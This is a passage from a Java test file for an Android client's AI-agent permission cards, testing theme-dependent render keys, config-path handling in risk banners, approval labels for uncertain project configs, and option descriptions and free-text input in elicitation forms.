        String shiseDarkKey = PermCardStateHelper.buildRenderKey(blk, null, false, false, "shise", true, 1.0f, false, 0xFF8AB4F8, 102);
        String accentShiftKey = PermCardStateHelper.buildRenderKey(blk, null, false, false, "native", true, 1.0f, false, 0xFFE53935, 102);

        String lightFormKey = PermCodexBridgeHelper.buildFormRenderKey(blk, null, lightStateKey);
        String darkFormKey = PermCodexBridgeHelper.buildFormRenderKey(blk, null, darkStateKey);
        String darkSameIdFormKey = PermCodexBridgeHelper.buildFormRenderKey(blk, null, darkSameIdKey);
        String shiseDarkFormKey = PermCodexBridgeHelper.buildFormRenderKey(blk, null, shiseDarkKey);
        String accentShiftFormKey = PermCodexBridgeHelper.buildFormRenderKey(blk, null, accentShiftKey);

        check(!lightFormKey.equals(darkFormKey), "Codex form render key changes on light -> dark theme switch");
        check(!lightFormKey.equals(darkSameIdFormKey), "Codex form render key changes on theme.dark toggle even with same identity");
        check(!darkFormKey.equals(shiseDarkFormKey), "Codex form render key changes on skin switch in dark mode");
        check(!darkFormKey.equals(accentShiftFormKey), "Codex form render key changes on accent switch");

        // 3) Structural contract: PermElicitationFormView.rebuild() refreshes cardBg chrome on every bind()
        String formSrc = readRepoFile("android/java/ha/chi/neo/ui/widgets/PermElicitationFormView.java");
        int rebuildIdx = formSrc.indexOf("private void rebuild()");
        int headerIdx = formSrc.indexOf("private void addHeaderRow(");
        check(rebuildIdx > 0 && headerIdx > rebuildIdx, "PermElicitationFormView defines rebuild() before addHeaderRow()");
        String rebuildBody = formSrc.substring(rebuildIdx, headerIdx);
        check(rebuildBody.contains("PageShellKit.applyCardChrome(this, theme, cardBg, 14, 12)"),
            "PermElicitationFormView.rebuild() re-applies PageShellKit.applyCardChrome(this, theme, cardBg, 14, 12) so rebound dark cards repaint background");
    }

    private static void testProjectConfigBannerAndUncertainLabel() {
        // 1) ProjectConfig & UserConfig must NOT emit workspace dir path into highRiskTokens (no bogus 高危命令片段 banner)
        String projJson = "{\"dir\":\"/data/user/0/ha.chi.codnexture/files/workspace\",\"risks\":[\".agents/skills/oneshot-patch: symlink\"],"
            + "\"guard\":{\"cat\":\"project\",\"what\":\"/data/user/0/ha.chi.codnexture/files/workspace\"}}";
        LiveStatusModels.PendingPermInfo projLive = new LiveStatusModels.PendingPermInfo(
            "p-proj-1", "r-1", "ProjectConfig", "ProjectConfig", "", projJson,
            "", "", List.of(), false, "project", "/data/user/0/ha.chi.codnexture/files/workspace",
            false, false, List.of(), false, 12L, false, true, "", "boot-1"
        );
        PermCardBlock projBlk = new PermCardBlock("b-p1", "m-1", "assistant", "p-proj-1", "ProjectConfig", "", projJson, "", false);
        ApprovalElicitationCard projCard = PermCodexBridgeHelper.buildCard(projBlk, projLive, 12L);
        check(projCard.highRiskTokens().isEmpty(),
            "ProjectConfig must NOT populate highRiskTokens with workspace path, got: " + projCard.highRiskTokens());
        check(projCard.humanCheckpoint(), "ProjectConfig still keeps humanCheckpoint=true");

        String ucJson = "{\"changes\":[{\"rel\":\".codex/config.toml\"}],\"guard\":{\"cat\":\"userconf\",\"what\":\".codex/config.toml\"}}";
        PermCardBlock ucBlk = new PermCardBlock("b-u1", "m-1", "assistant", "p-uc-1", "UserConfig", "", ucJson, "", false);
        ApprovalElicitationCard ucCard = PermCodexBridgeHelper.buildCard(ucBlk, null, 12L);
        check(ucCard.highRiskTokens().isEmpty(),
            "UserConfig must NOT populate highRiskTokens with config path, got: " + ucCard.highRiskTokens());

        // 2) ProjectConfig with uncertain:true shows 仅本次允许; normal ProjectConfig keeps 允许并记住
        PermElicitationFormView.PresentationOverrides uncOv = PermCodexBridgeHelper.buildPresentationOverrides(
            "ProjectConfig", projLive, Map.of("dir", "/ws", "uncertain", true, "guard", Map.of("cat", "project", "what", "/ws")), true
        );
        check("仅本次允许".equals(uncOv.approveLabel()) && "不加载".equals(uncOv.declineLabel()),
            "uncertain ProjectConfig uses 仅本次允许 / 不加载, got: " + uncOv.approveLabel());

        PermElicitationFormView.PresentationOverrides normalOv = PermCodexBridgeHelper.buildPresentationOverrides(
            "ProjectConfig", projLive, Map.of("dir", "/ws", "guard", Map.of("cat", "project", "what", "/ws")), true
        );
        check("允许并记住".equals(normalOv.approveLabel()) && "不加载".equals(normalOv.declineLabel()),
            "trustable ProjectConfig keeps 允许并记住 / 不加载, got: " + normalOv.approveLabel());

        // 3) AGY PermCardActionsHelper also detects uncertain flag in live detail
        LiveStatusModels.PendingPermInfo agyUnc = new LiveStatusModels.PendingPermInfo(
            "p-agy-u", "r-1", "ProjectConfig", "ProjectConfig", "", "{\"dir\":\"/ws\",\"uncertain\":true}",
            "", "", List.of(), false, "project", "/ws", false, false, List.of()
        );
        check(PermCardActionsHelper.isUncertainProjectPerm(agyUnc), "AGY detects uncertain:true in ProjectConfig detail");
        check(!PermCardActionsHelper.isUncertainProjectPerm(projLive), "AGY returns false when uncertain absent");
    }

    private static void testCodexAskOptionDescriptionsAndOtherInput() {
        String askJson = "{\"questions\":["
            + "{\"id\":\"q_env\",\"header\":\"环境\",\"question\":\"选择部署方式\",\"description\":\"决定发布流程\","
            + "\"options\":[{\"label\":\"灰度\",\"description\":\"仅 10% 流量\"},{\"label\":\"全量\",\"description\":\"直接全量上线\"}]},"
            + "{\"id\":\"q_strict\",\"question\":\"确认操作\",\"isOther\":false,"
            + "\"options\":[{\"label\":\"继续\",\"description\":\"立即执行\"}]}"
            + "]}";
        Map<String, Object> askMap = MiniJson.asObj(MiniJson.parse(askJson));
        PermElicitationFormView.PresentationOverrides ov = PermCodexBridgeHelper.buildPresentationOverrides(
            "item/tool/requestUserInput", null, askMap, true
        );
        PermElicitationSelectHelper.FieldExtra e0 = ov.fieldExtra("q_env");
        check("决定发布流程".equals(e0.description()), "extracts question description");
        check("仅 10% 流量".equals(e0.optionDescription("灰度")) && "直接全量上线".equals(e0.optionDescription("全量")),
            "extracts per-option descriptions for Codex ask card before submission");
        check(e0.allowOther(), "requestUserInput defaults allowOther=true");
        PermElicitationSelectHelper.FieldExtra e1 = ov.fieldExtra("q_strict");
        check(!e1.allowOther() && "立即执行".equals(e1.optionDescription("继续")),
            "respects explicit isOther=false while keeping option description");

        // Strict MCP elicitation enum keeps allowOther=false
        Map<String, Object> mcpMap = MiniJson.asObj(MiniJson.parse(
            "{\"requestedSchema\":{\"type\":\"object\",\"properties\":{\"region\":{\"title\":\"区域\",\"description\":\"选择机房\",\"enum\":[\"us\",\"eu\"]}}}}"
        ));
        PermElicitationSelectHelper.FieldExtra mcpEx = PermElicitationSelectHelper.extractFieldExtras(mcpMap, null).get("region");
        check(mcpEx != null && !mcpEx.allowOther() && "选择机房".equals(mcpEx.description()),
            "MCP requestedSchema keeps allowOther=false and preserves property description");

        // Free-text resolution for single-select & multi-select
        check("自定义回答".equals(PermElicitationSelectHelper.resolveSelectValue(false, List.of("灰度"), "  自定义回答  ")),
            "single-select free-text overrides checked option");
        check("灰度".equals(PermElicitationSelectHelper.resolveSelectValue(false, List.of("灰度"), "   ")),
            "single-select falls back to checked option when free-text blank");
        check("灰度, 补充说明".equals(PermElicitationSelectHelper.resolveSelectValue(true, List.of("灰度"), "补充说明")),
            "multi-select combines checked options and free-text");
    }

    private static String readRepoFile(String relPath) {
        try {
            String repoProp = System.getProperty("repo.root", "").trim();
            if (!repoProp.isEmpty()) {
                Path p = Paths.get(repoProp).resolve(relPath);
                if (Files.exists(p)) return Files.readString(p, StandardCharsets.UTF_8);
            }
            Path cur = Paths.get("").toAbsolutePath();
            while (cur != null) {
                Path cand = cur.resolve(relPath);
                if (Files.exists(cand)) return Files.readString(cand, StandardCharsets.UTF_8);
                cur = cur.getParent();
            }
            throw new AssertionError("Cannot locate repo file: " + relPath);
        } catch (java.io.IOException e) {
            throw new AssertionError("Failed reading " + relPath, e);
        }
    }

    private static String jsonStr(String s) {
        return "\"" + s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n") + "\"";
    }
}
